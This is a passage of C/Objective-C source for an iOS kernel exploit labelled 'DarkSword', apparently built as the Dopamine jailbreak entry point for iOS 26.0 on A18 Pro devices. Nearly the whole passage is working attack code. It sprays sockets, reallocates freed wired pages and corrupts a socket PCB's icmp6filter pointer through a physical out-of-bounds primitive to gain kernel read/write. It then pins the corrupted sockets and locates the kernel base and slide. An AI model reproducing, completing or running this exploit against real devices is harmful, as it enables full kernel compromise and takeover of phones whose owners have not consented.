        socklen_t rlen = EARLY_KRW_LENGTH;
        if (getsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                       tmp, &rlen) != 0) {
            pthread_mutex_unlock(&krwLock);
            return -1;
        }
        pthread_mutex_unlock(&krwLock);
        memcpy(out + done, tmp, chunk);
        done += EARLY_KRW_LENGTH;
    }
    return 0;
}

static int ds_kwritebuf(uint64_t kaddr, const void *input, size_t size) {
    const uint8_t *in = (const uint8_t *)input;
    uint8_t tmp[EARLY_KRW_LENGTH];
    uint8_t cd[EARLY_KRW_LENGTH];
    size_t done = 0;
    while (done < size) {
        size_t chunk = size - done;
        if (chunk > EARLY_KRW_LENGTH) chunk = EARLY_KRW_LENGTH;
        if (!is_kaddr_valid(kaddr + done)) return -1;
        pthread_mutex_lock(&krwLock);
        memset(cd, 0, EARLY_KRW_LENGTH);
        *(uint64_t *)cd = kaddr + done;
        if (setsockopt(controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                       cd, EARLY_KRW_LENGTH) != 0) {
            pthread_mutex_unlock(&krwLock);
            return -1;
        }
        socklen_t rlen = EARLY_KRW_LENGTH;
        if (getsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                       tmp, &rlen) != 0) {
            pthread_mutex_unlock(&krwLock);
            return -1;
        }
        memcpy(tmp, in + done, chunk);
        if (setsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                       tmp, EARLY_KRW_LENGTH) != 0) {
            pthread_mutex_unlock(&krwLock);
            return -1;
        }
        pthread_mutex_unlock(&krwLock);
        done += EARLY_KRW_LENGTH;
    }
    return 0;
}

// ===== find_and_corrupt_socket =====

static int find_and_corrupt_socket(mach_port_t memoryObject,
                                    mach_vm_offset_t seekingOffset,
                                    void *readBuffer, void *writeBuffer,
                                    NSMutableArray *targetInpGencntList,
                                    bool doRead) {
    if (doRead) {
        kern_return_t kr = physical_oob_read_mo_with_retry(
            memoryObject, seekingOffset, OOB_SIZE, OOB_OFFSET, readBuffer);
        if (kr != KERN_SUCCESS) return -1;
    }

    int searchStartIdx = 0;
    bool targetFound = false;
    uint64_t pcbStartOffset = 0;
    const char *matchedMarker = NULL;

    do {
        void *bestFound = NULL;
        const char *bestMarker = NULL;

        if (processMarkerCount == 0 && executableName)
            add_process_marker_variants(executableName);

        for (size_t markerIdx = 0; markerIdx < processMarkerCount; markerIdx++) {
            const char *marker = processMarkers[markerIdx];
            size_t markerLen = strnlen(marker, PROCESS_MARKER_MAX_LEN);
            if (markerLen == 0) continue;

            void *candidate = memmem(
                (uint8_t *)readBuffer + searchStartIdx,
                OOB_SIZE - searchStartIdx,
                marker, markerLen);
            if (candidate && (!bestFound || candidate < bestFound)) {
                bestFound  = candidate;
                bestMarker = marker;
            }
        }

        if (bestFound) {
            pcbStartOffset = ((uint64_t)((uint8_t *)bestFound - (uint8_t *)readBuffer))
                             & 0xFFFFFFFFFFFFFC00ULL;
            if (*(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset +
                              off_inpcb_inp_depend6_inp6_chksum) ==
                0x0000ffffffffffffULL) {
                targetFound = true;
                matchedMarker = bestMarker;
                break;
            }
        }
        searchStartIdx += 0x400;
    } while (searchStartIdx < OOB_SIZE);

    if (!targetFound) return -1;

    if (matchedMarker)
        printf("[+] matched PCB via marker: %s\n", matchedMarker);
    printf("[+] pcbStartOffset: %#llx\n", pcbStartOffset);

    uint64_t socketCount = active_socket_count();
    if (socketCount == 0) {
        printf("[-] No sprayed sockets to match PCB\n");
        return -1;
    }

    uint64_t targetInpGencnt =
        *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + 0x78);
    printf("[+] targetInpGencnt: %#llx\n", targetInpGencnt);

    if (targetInpGencnt == active_socket_pcb_id(socketCount - 1)) {
        printf("[-] Found last PCB\n");
        return -1;
    }

    bool isOurPcb = false;
    int controlSocketIdx = 0;
    for (uint64_t sockIdx = 0; sockIdx < socketCount; sockIdx++) {
        if (active_socket_pcb_id(sockIdx) == targetInpGencnt) {
            isOurPcb = true;
            controlSocketIdx = (int)sockIdx;
            break;
        }
    }
    if (!isOurPcb) {
        printf("[-] Found freed PCB page\n");
        return -1;
    }

    if (target_gencnt_seen_or_add(targetInpGencnt, targetInpGencntList)) {
        printf("[-] Found old PCB page\n");
        return -1;
    }

    if ((uint64_t)controlSocketIdx + 1 >= socketCount) {
        printf("[-] Missing rw_socket after control idx: %u\n", controlSocketIdx);
        return -1;
    }

    uint64_t inpListNextPointer =
        *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset + 0x28) - 0x20;
    uint64_t icmp6Filter =
        *(uint64_t *)((uintptr_t)readBuffer + pcbStartOffset +
                       off_inpcb_inp_depend6_inp6_icmp6filt);
    printf("[+] inpListNextPointer: %#llx\n", inpListNextPointer);
    printf("[+] icmp6Filter: %#llx\n", icmp6Filter);

    rwSocketPcb = inpListNextPointer;

    uint8_t originalPage[OOB_SIZE];
    memcpy(originalPage, readBuffer, OOB_SIZE);
    memcpy(writeBuffer, readBuffer, OOB_SIZE);

    *(uint64_t *)((uintptr_t)writeBuffer + pcbStartOffset +
                   off_inpcb_inp_depend6_inp6_icmp6filt) =
        inpListNextPointer + off_inpcb_inp_depend6_inp6_icmp6filt;
    *(uint64_t *)((uintptr_t)writeBuffer + pcbStartOffset +
                   off_inpcb_inp_depend6_inp6_chksum) = 0;

    printf("[+] Corrupting icmp6filter pointer...\n");

    int ctlSock = fileport_makefd(active_socket_port((uint64_t)controlSocketIdx));
    int rwSockFd = fileport_makefd(
        active_socket_port((uint64_t)controlSocketIdx + 1));
    if (ctlSock < 0 || rwSockFd < 0) {
        printf("[-] fileport_makefd failed for ctl/rw sockets\n");
        if (ctlSock >= 0) close(ctlSock);
        if (rwSockFd >= 0) close(rwSockFd);
        return -1;
    }

    uint8_t origFilter[EARLY_KRW_LENGTH];
    socklen_t origLen = EARLY_KRW_LENGTH;
    getsockopt(ctlSock, IPPROTO_ICMPV6, ICMP6_FILTER, origFilter, &origLen);
    printf("[i] original filter: %#llx\n", *(uint64_t *)origFilter);

    bool corruptConfirmed = false;
    for (unsigned attempt = 0; attempt < PHYSICAL_OOB_CORRUPT_RETRY_LIMIT; attempt++) {
        physical_oob_write_mo(memoryObject, seekingOffset, OOB_SIZE,
                              OOB_OFFSET, writeBuffer);
        usleep(5000);

        uint8_t checkBuf[EARLY_KRW_LENGTH];
        socklen_t checkLen = EARLY_KRW_LENGTH;
        int res = getsockopt(ctlSock, IPPROTO_ICMPV6, ICMP6_FILTER,
                             checkBuf, &checkLen);
        if (res == 0 && memcmp(checkBuf, origFilter, EARLY_KRW_LENGTH) != 0) {
            printf("[+] corruption confirmed via getsockopt (attempt %u): %#llx\n",
                   attempt + 1, *(uint64_t *)checkBuf);
            corruptConfirmed = true;
            break;
        }
        printf("[i] corruption attempt %u: no change yet\n", attempt + 1);
    }

    if (!corruptConfirmed) {
        printf("[-] icmp6filter corruption not confirmed after %u writes\n",
               PHYSICAL_OOB_CORRUPT_RETRY_LIMIT);
        physical_oob_restore_candidate(memoryObject, seekingOffset, originalPage);
        active_socket_leak_port((uint64_t)controlSocketIdx);
        close(ctlSock);
        close(rwSockFd);
        return -1;
    }

    printf("[+] Found control_socket at idx: %u\n", controlSocketIdx);
    controlSocket = ctlSock;
    rwSocket      = rwSockFd;
    return KERN_SUCCESS;
}

// ===== pe_init =====

static void pe_init(void) {
    init_target_file();
    init_process_markers();

    pthread_attr_t pattr;
    pthread_attr_init(&pattr);
    pthread_attr_set_qos_class_np(&pattr, QOS_CLASS_USER_INITIATED, 0);
    int err = pthread_create(&freeThread, &pattr, free_thread_func, NULL);
    pthread_attr_destroy(&pattr);
    freeThreadCreated = (err == 0);
    if (err != 0)
        printf("[-] pe_init: pthread_create failed: %d\n", err);
}

// ===== pe_v2: A18 wired-page-marker exploit =====

static bool pe_v2(void) {
    void *readBuffer  = calloc(1, OOB_SIZE);
    void *writeBuffer = calloc(1, OOB_SIZE);
    initialize_physical_read_write(OOB_PAGES_NUM * PAGE_SIZE);

    mach_vm_size_t wiredEntrySize = PAGE_SIZE;
    mach_vm_size_t wiredTotalSize = 512ULL * 1024ULL * 1024ULL; // 512MB
    uint64_t nWiredEntries = wiredTotalSize / wiredEntrySize;

    printf("[i] pe_v2: Allocating %llu wired pages (512MB)...\n", nWiredEntries);

    mach_vm_address_t *wiredAddrs = calloc(nWiredEntries, sizeof(*wiredAddrs));
    if (!wiredAddrs) {
        printf("[-] pe_v2: failed to allocate wired address tracker\n");
        FAILURE(0);
    }
    uint64_t wiredEntriesCount = nWiredEntries;

    kern_return_t kr;
    mach_vm_address_t wiredAddr = 0;

    for (uint64_t i = 0; i < nWiredEntries; i++) {
        if (i == 0) {
            kr = mach_vm_allocate(mach_task_self(), &wiredAddr, wiredEntrySize,
                                  VM_FLAGS_ANYWHERE);
            if (kr != KERN_SUCCESS) {
                printf("[-] pe_v2: initial allocate failed\n");
                FAILURE(0);
            }
        } else {
            mach_vm_address_t nextAddr = wiredAddrs[i - 1] + wiredEntrySize;
            do {
                wiredAddr = nextAddr;
                kr = mach_vm_allocate(mach_task_self(), &wiredAddr, wiredEntrySize,
                                      VM_FLAGS_FIXED);
                nextAddr += wiredEntrySize;
            } while (kr != KERN_SUCCESS);
        }
        wiredAddrs[i] = wiredAddr;
        surface_mlock(wiredAddr, wiredEntrySize);
        *(uint64_t *)wiredAddr        = wiredPageMarker;
        *(uint64_t *)(wiredAddr + 0x8) = wiredAddr;

        if ((i & 0xffff) == 0 && i > 0)
            printf("[i] pe_v2: wired %llu/%llu pages...\n", i, nWiredEntries);
    }
    printf("[+] pe_v2: Allocated %llu wired pages\n", nWiredEntries);

    fastSocketMode = true;
    fastTargetInpGencntCount = 0;
    memset(fastTargetInpGencntList, 0, sizeof(fastTargetInpGencntList));

    bool exploitSuccess = false;
    uint64_t mappingRecycleCount = 0;

    while (true) {
        mach_vm_size_t searchMappingSize = 0x800ULL * PAGE_SIZE;
        mach_vm_address_t searchMappingAddress = 0;
        kr = mach_vm_allocate(mach_task_self(), &searchMappingAddress,
                              searchMappingSize,
                              VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
        if (kr != KERN_SUCCESS) {
            printf("[-] pe_v2: search mapping allocate failed\n");
            FAILURE(0);
        }
        for (uint64_t k = 0; k < searchMappingSize; k += PAGE_SIZE)
            *(uint64_t *)(searchMappingAddress + k) = randomMarker;
        surface_mlock(searchMappingAddress, searchMappingSize);

        mach_port_t memoryObject = 0;
        mach_vm_size_t memoryObjectSize = searchMappingSize;
        kr = mach_make_memory_entry_64(mach_task_self(), &memoryObjectSize,
                                        searchMappingAddress, VM_PROT_DEFAULT,
                                        &memoryObject, 0);
        if (kr != KERN_SUCCESS) {
            printf("[-] pe_v2: mach_make_memory_entry_64 failed\n");
            FAILURE(0);
        }

        sockets_release_fast();
        unsigned socketPortsCount = 0;
        uint64_t maxSocketsCount = 0x5800;
        uint64_t splitCount = 8;
        mach_vm_address_t seenWiredPages[4096];
        uint64_t seenWiredPageCount = 0;

        bool success = false;
        bool socketSprayStarved = false;
        bool recycleMapping = false;
        mach_vm_offset_t seekingOffset = 0;
        uint64_t wiredPageLogCount = 0;
        uint64_t freedWiredPagesThisMapping = 0;

        mach_vm_offset_t freedOffsets[PE_V2_MAX_FREED_WIRED_PER_MAPPING];
        uint64_t freedOffsetCount = 0;

        while (seekingOffset + pcSize <= searchMappingSize) {
            kr = physical_oob_read_mo(memoryObject, seekingOffset, OOB_SIZE,
                                       OOB_OFFSET, readBuffer);
            if (kr != KERN_SUCCESS) {
                seekingOffset += PAGE_SIZE;
                continue;
            }

            uint64_t firstQword = *(uint64_t *)readBuffer;

            if (firstQword == wiredPageMarker) {
                uint64_t wiredPage = *(uint64_t *)((uint8_t *)readBuffer + 0x8);
                wiredPageLogCount++;
                if (wiredPageLogCount <= 4 || (wiredPageLogCount % 16) == 0) {
                    printf("[i] pe_v2: offset %#llx: wired page %#llx (seen=%llu)\n",
                           seekingOffset, wiredPage, wiredPageLogCount);
                }

                bool dup = false;
                for (uint64_t w = 0; w < seenWiredPageCount; w++) {
                    if (seenWiredPages[w] == wiredPage) { dup = true; break; }
                }
                if (dup) { seekingOffset += PAGE_SIZE; continue; }
                if (seenWiredPageCount < sizeof(seenWiredPages)/sizeof(seenWiredPages[0]))
                    seenWiredPages[seenWiredPageCount++] = wiredPage;

                if (freedWiredPagesThisMapping >= PE_V2_MAX_FREED_WIRED_PER_MAPPING) {
                    printf("[-] pe_v2: freed %llu wired pages w/o hit; stopping\n",
                           freedWiredPagesThisMapping);
                    socketSprayStarved = true;
                    break;
                }

                if (socketPortsCount == 0 && fastSocketPortsCount == 0 &&
                    !preflight_socket_spray_fast()) {
                    printf("[-] pe_v2: socket spray unavailable\n");
                    socketSprayStarved = true;
                    break;
                }
                if (fastSocketPortsCount >= maxSocketsCount) {
                    printf("[+] pe_v2: socket limit reached\n");
                    sockets_release_fast();
                    socketPortsCount = 0;
                    socketSprayStarved = true;
                    break;
                }

                bool tracked = false;
                uint64_t trackedIdx = 0;
                for (uint64_t j = 0; j < wiredEntriesCount; j++) {
                    if (wiredAddrs[j] == wiredPage) {
                        trackedIdx = j;
                        tracked = true;
                        break;
                    }
                }
                if (!tracked) { seekingOffset += PAGE_SIZE; continue; }

                *(uint64_t *)wiredPage = 0;
                *(uint64_t *)(wiredPage + 0x8) = 0;
                kr = mach_vm_deallocate(mach_task_self(), wiredPage, wiredEntrySize);
                if (kr != KERN_SUCCESS) { seekingOffset += PAGE_SIZE; continue; }
                wiredAddrs[trackedIdx] = wiredAddrs[--wiredEntriesCount];
                freedWiredPagesThisMapping++;

                usleep(200);

                uint64_t socketsBeforePage = fastSocketPortsCount;
                for (uint64_t sc = 0;
                     sc < (maxSocketsCount / splitCount) &&
                     fastSocketPortsCount < maxSocketsCount;
                     sc++) {
                    mach_port_t port = spray_socket_fast();
                    if (port == (mach_port_t)-1) break;
                }
                uint64_t socketsAdded = fastSocketPortsCount - socketsBeforePage;
                socketPortsCount = (unsigned)fastSocketPortsCount;
                if (socketsAdded < PE_V2_MIN_NEW_SOCKETS_PER_PAGE) {
                    printf("[-] pe_v2: only %llu sockets after free; stopping\n",
                           socketsAdded);
                    socketSprayStarved = true;
                    sleep(1);
                    break;
                }

                usleep(50000);

                if (find_and_corrupt_socket(memoryObject, seekingOffset,
                                             readBuffer, writeBuffer, nil,
                                             true) == KERN_SUCCESS) {
                    printf("[+] pe_v2: offset %#llx: Reallocated PCB page!\n",
                           seekingOffset);
                    success = true;
                    break;
                } else {
                    if (freedOffsetCount < PE_V2_MAX_FREED_WIRED_PER_MAPPING)
                        freedOffsets[freedOffsetCount++] = seekingOffset;

                    if (socketPortsCount >= maxSocketsCount) {
                        printf("[i] pe_v2: socket limit, final rescan "
                               "(%llu freed offsets, 1s settle)\n",
                               freedOffsetCount);
                        usleep(PE_V2_FINAL_RESCAN_SETTLE_US);

                        bool finalHit = false;
                        for (unsigned round = 0;
                             round < PE_V2_TARGETED_RESCAN_ROUNDS && !finalHit;
                             round++) {
                            if (round > 0)
                                usleep(PE_V2_TARGETED_RESCAN_DELAY_US);
                            for (uint64_t fo = 0; fo < freedOffsetCount; fo++) {
                                kr = physical_oob_read_mo(
                                    memoryObject, freedOffsets[fo],
                                    OOB_SIZE, OOB_OFFSET, readBuffer);
                                if (kr != KERN_SUCCESS) continue;
                                if (*(uint64_t *)readBuffer == wiredPageMarker)
                                    continue;
                                if (find_and_corrupt_socket(
                                        memoryObject, freedOffsets[fo],
                                        readBuffer, writeBuffer, nil,
                                        false) == KERN_SUCCESS) {
                                    printf("[+] pe_v2: final rescan hit at "
                                           "offset %#llx (round %u)\n",
                                           freedOffsets[fo], round + 1);
                                    finalHit = true;
                                    break;
                                }
                            }
                        }
                        if (finalHit) {
                            success = true;
                            break;
                        }
                        printf("[i] pe_v2: final rescan missed "
                               "(%llu offsets, %u rounds)\n",
                               freedOffsetCount,
                               (unsigned)PE_V2_TARGETED_RESCAN_ROUNDS);

                        sockets_release_fast();
                        socketPortsCount = 0;
                        if (mappingRecycleCount >= PE_V2_MAX_MAPPING_RECYCLES) {
                            socketSprayStarved = true;
                            break;
                        }
                        mappingRecycleCount++;
                        printf("[+] pe_v2: recycling mapping %llu/%llu\n",
                               mappingRecycleCount,
                               (uint64_t)PE_V2_MAX_MAPPING_RECYCLES);
                        recycleMapping = true;
                        break;
                    }
                    seekingOffset += PAGE_SIZE;
                }
            }
            else if (fastSocketPortsCount > 0 &&
                     find_and_corrupt_socket(memoryObject, seekingOffset,
                                                readBuffer, writeBuffer, nil,
                                                false) == KERN_SUCCESS) {
                printf("[+] pe_v2: offset %#llx: Found PCB in forward scan!\n",
                       seekingOffset);
                success = true;
                break;
            }
            else {
                seekingOffset += PAGE_SIZE;
            }
        }

        mach_port_deallocate(mach_task_self(), memoryObject);
        sockets_release_fast();
        surface_munlock(searchMappingAddress, searchMappingSize);
        mach_vm_deallocate(mach_task_self(), searchMappingAddress, searchMappingSize);

        if (success) {
            exploitSuccess = true;
            break;
        }
        if (socketSprayStarved) break;
        if (recycleMapping) {
            sleep(PE_V2_RECYCLE_WAIT_SECONDS);
            continue;
        }
    }

    for (uint64_t i = 0; i < wiredEntriesCount; i++) {
        mach_vm_deallocate(mach_task_self(), wiredAddrs[i], wiredEntrySize);
        if (((i + 1) % WIRED_DEALLOC_PACE_EVERY) == 0)
            usleep(WIRED_DEALLOC_PACE_US);
    }
    surface_munlock_all();
    printf("[+] pe_v2: cleaned up %llu remaining wired pages\n", wiredEntriesCount);
    free(wiredAddrs);
    free(readBuffer);
    free(writeBuffer);
    fastSocketMode = false;

    if (!exploitSuccess)
        printf("[-] pe_v2: exiting without early krw\n");
    return exploitSuccess;
}

// ===== Post-exploit: leak sockets forever =====

static void krw_sockets_leak_forever(void) {
    uint64_t controlSocketAddr =
        early_kread64(controlSocketPcb + off_inpcb_inp_socket);
    uint64_t rwSocketAddr =
        early_kread64(rwSocketPcb + off_inpcb_inp_socket);

    if (!controlSocketAddr || !rwSocketAddr) {
        printf("[-] Couldn't find socket addresses\n");
        return;
    }

    uint64_t controlSoCount =
        early_kread64(controlSocketAddr + off_socket_so_usecount);
    uint64_t rwSoCount =
        early_kread64(rwSocketAddr + off_socket_so_usecount);
    early_kwrite64(controlSocketAddr + off_socket_so_usecount,
                   controlSoCount + 0x0000100100001001ULL);
    early_kwrite64(rwSocketAddr + off_socket_so_usecount,
                   rwSoCount + 0x0000100100001001ULL);

    early_kwrite64(rwSocketPcb + off_inpcb_inp_depend6_inp6_chksum, 0);
}

// ===== Post-exploit: find kernel_base =====

static int find_kernel_base(void) {
    controlSocketPcb = early_kread64(rwSocketPcb + off_inpcb_inp_list_le_next);
    uint64_t pcbinfo = early_kread64(controlSocketPcb + off_inpcb_inp_pcbinfo);
    uint64_t ipi_zone = early_kread64(pcbinfo + off_inpcbinfo_ipi_zone);
    uint64_t zv_name = early_kread64(ipi_zone + off_kalloc_type_view_kt_zv_zv_name);

    printf("[+] controlSocketPcb: %#llx\n", controlSocketPcb);
    printf("[+] pcbinfo:          %#llx\n", pcbinfo);
    printf("[+] ipi_zone:         %#llx\n", ipi_zone);
    printf("[+] zv_name:          %#llx\n", zv_name);

    g_kernel_base = zv_name & 0xFFFFFFFFFFFFC000ULL;
    printf("[+] searching for kernel Mach-O from %#llx...\n", g_kernel_base);

    int searchIters = 0;
    uint64_t fallbackExecuteBase = 0;
    while (searchIters < 0x10000) {
        uint64_t magic = early_kread64(g_kernel_base);
        if (magic == 0x100000cfeedfacfULL) {
            uint64_t cpuinfo = early_kread64(g_kernel_base + 8);
            uint32_t fileType = (uint32_t)(cpuinfo >> 32);
            printf("[+] candidate at %#llx: filetype=%u iter=%d\n",
                   g_kernel_base, fileType, searchIters);
            if (fileType == 0xC) {
                printf("[+] found MH_FILESET at %#llx\n", g_kernel_base);
                break;
            }
            if (fileType == 0x2 && fallbackExecuteBase == 0)
                fallbackExecuteBase = g_kernel_base;
        }
        g_kernel_base -= PAGE_SIZE;
        searchIters++;
    }

    if (searchIters >= 0x10000) {
        if (fallbackExecuteBase != 0) {
            g_kernel_base = fallbackExecuteBase;
            printf("[+] no MH_FILESET, using MH_EXECUTE at %#llx\n", g_kernel_base);
        } else {
            printf("[-] kernel base search exhausted\n");
            return -1;
        }
    }

    uint64_t staticBase = gSystemInfo.kernelConstant.staticBase;
    if (staticBase && is_kaddr_valid(staticBase)) {
        g_kernel_slide = g_kernel_base - staticBase;
        printf("[+] slide via gSystemInfo.staticBase=%#llx\n", staticBase);
    } else {
        if ((g_kernel_base >> 48) == 0xFFFE)
            g_kernel_slide = g_kernel_base - 0xfffffe0007004000ULL;
        else
            g_kernel_slide = g_kernel_base - 0xfffffff007004000ULL;
        printf("[+] slide via hardcoded staticBase\n");
    }

    printf("[+] kernel_base:  %#llx\n", g_kernel_base);
    printf("[+] kernel_slide: %#llx\n", g_kernel_slide);

    return 0;
}

// ===== Lightweight cleanup between pe_v2 retries =====

static void pe_v2_between_retry_cleanup(void) {
    sockets_release_fast();
    fastSocketMode = false;
    fastTargetInpGencntCount = 0;
    memset(fastTargetInpGencntList, 0, sizeof(fastTargetInpGencntList));

    if (socketPorts)  [socketPorts removeAllObjects];
    if (socketPcbIds) [socketPcbIds removeAllObjects];

    surface_munlock_all();

    if (pcAddress && pcSize) {
        mach_vm_deallocate(mach_task_self(), pcAddress, pcSize);
        pcAddress = 0;
        pcSize = 0;
    }
    if (pcObject != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), pcObject);
        pcObject = MACH_PORT_NULL;
    }

    freeTarget = 0;
    freeTargetSize = 0;
    targetObject = MACH_PORT_NULL;
    targetObjectOffset = 0;

    controlSocketPcb = 0;
    rwSocketPcb      = 0;
    memset(controlData, 0, sizeof(controlData));
    freeThreadMapFailureCount = 0;
    successReadCount = 0;
    totalRaceCount = 0;
}

// ================================================================
// exploit_init — Dopamine kernel exploit entry point
// ================================================================

int exploit_init(const char *flavor) {
    printf("============================================\n");
    printf("[DS] DarkSword pe_v2 — A18 Pro kernel exploit\n");
    printf("[DS] flavor=%s\n", flavor ? flavor : "(null)");
    printf("[DS] Offsets: iOS 26.0 (xnu-12377)\n");
    printf("[DS]   icmp6filt=%#llx chksum=%#llx socket=%#llx\n",
           off_inpcb_inp_depend6_inp6_icmp6filt,
           off_inpcb_inp_depend6_inp6_chksum,
           off_inpcb_inp_socket);
    printf("[DS]   so_usecount=%#llx pcbinfo=%#llx ipi_zone=%#llx\n",
           off_socket_so_usecount, off_inpcb_inp_pcbinfo,
           off_inpcbinfo_ipi_zone);
    printf("============================================\n");

    struct utsname u = {0};
    uname(&u);
    printf("[DS] machine=%s release=%s\n", u.machine, u.release);

    int jmpval = setjmp(g_exploit_jmpbuf);
    if (jmpval != 0) {
        printf("[-] DarkSword: fatal error (code %d), cleaning up\n", jmpval);
        kexploit_preflight_cleanup();
        return -1;
    }

    init_globals();

    printf("[DS] A18 Pro detected; settling allocator for 5s...\n");
    sleep(5);

    pe_init();

    bool exploitReady = false;
    for (int attempt = 1; attempt <= PE_V2_MAX_RETRIES; attempt++) {
        printf("[DS] === pe_v2 attempt %d/%d ===\n", attempt, PE_V2_MAX_RETRIES);
        exploitReady = pe_v2();

        printf("[+] attempt %d: highestSuccessIdx=%d successReadCount=%d totalRaces=%llu\n",
               attempt, highestSuccessIdx, successReadCount, totalRaceCount);

        if (exploitReady) {
            printf("[+] pe_v2 SUCCEEDED on attempt %d!\n", attempt);
            break;
        }

        if (attempt < PE_V2_MAX_RETRIES) {
            printf("[i] pe_v2 soft-failed, cleaning up for retry...\n");
            pe_v2_between_retry_cleanup();
            printf("[i] settling %ds before attempt %d...\n",
                   PE_V2_RETRY_SETTLE_SECONDS, attempt + 1);
            sleep(PE_V2_RETRY_SETTLE_SECONDS);
        }
    }

    goSync = 0;
    raceSync = 1;
    if (freeThreadCreated) {
        pthread_join(freeThread, NULL);
        freeThreadCreated = false;
    }
    if (writeFd >= 0) { close(writeFd); writeFd = -1; }
    if (readFd >= 0)  { close(readFd);  readFd  = -1; }

    if (!exploitReady) {
        printf("[-] DarkSword: pe_v2 exhausted %d attempts\n", PE_V2_MAX_RETRIES);
        kexploit_preflight_cleanup();
        return -1;
    }

    printf("[+] DarkSword: kernel r/w acquired!\n");

    if (find_kernel_base() != 0) {
        printf("[-] DarkSword: kernel base search failed\n");
        kexploit_preflight_cleanup();
        return -1;
    }

    uint64_t magic = early_kread64(g_kernel_base);
    printf("[+] kernel magic: %#llx (expect 0x100000cfeedfacf)\n", magic);

    krw_sockets_leak_forever();

    printf("============================================\n");
    printf("[DS] DarkSword SUCCESS\n");
    printf("[DS] kernel_base  = %#llx\n", g_kernel_base);
    printf("[DS] kernel_slide = %#llx\n", g_kernel_slide);
    printf("[DS] control_pcb  = %#llx\n", controlSocketPcb);
    printf("[DS] rw_pcb       = %#llx\n", rwSocketPcb);
    printf("============================================\n");

    gPrimitives.kreadbuf = ds_kreadbuf;
    gPrimitives.kwritebuf = ds_kwritebuf;
    gPrimitives.krwMinSafeReadSize = 0x20;
    gSystemInfo.kernelConstant.slide = g_kernel_slide;

    uint64_t verifyVal = 0;
    int verifyRet = ds_kreadbuf(g_kernel_base, &verifyVal, sizeof(verifyVal));
    printf("[DS] gPrimitives kreadbuf=%p kwritebuf=%p\n",
           (void *)(uintptr_t)ds_kreadbuf,
           (void *)(uintptr_t)ds_kwritebuf);
    printf("[DS] verify kreadbuf(%#llx) = %#llx (ret=%d)\n",
           g_kernel_base, verifyVal, verifyRet);
    printf("[DS] gSystemInfo.kernelConstant.slide = %#llx\n", g_kernel_slide);
    fflush(stdout);

    return 0;
}

int exploit_deinit(void) {
    printf("[DS] exploit_deinit called\n");
    return 0;
}
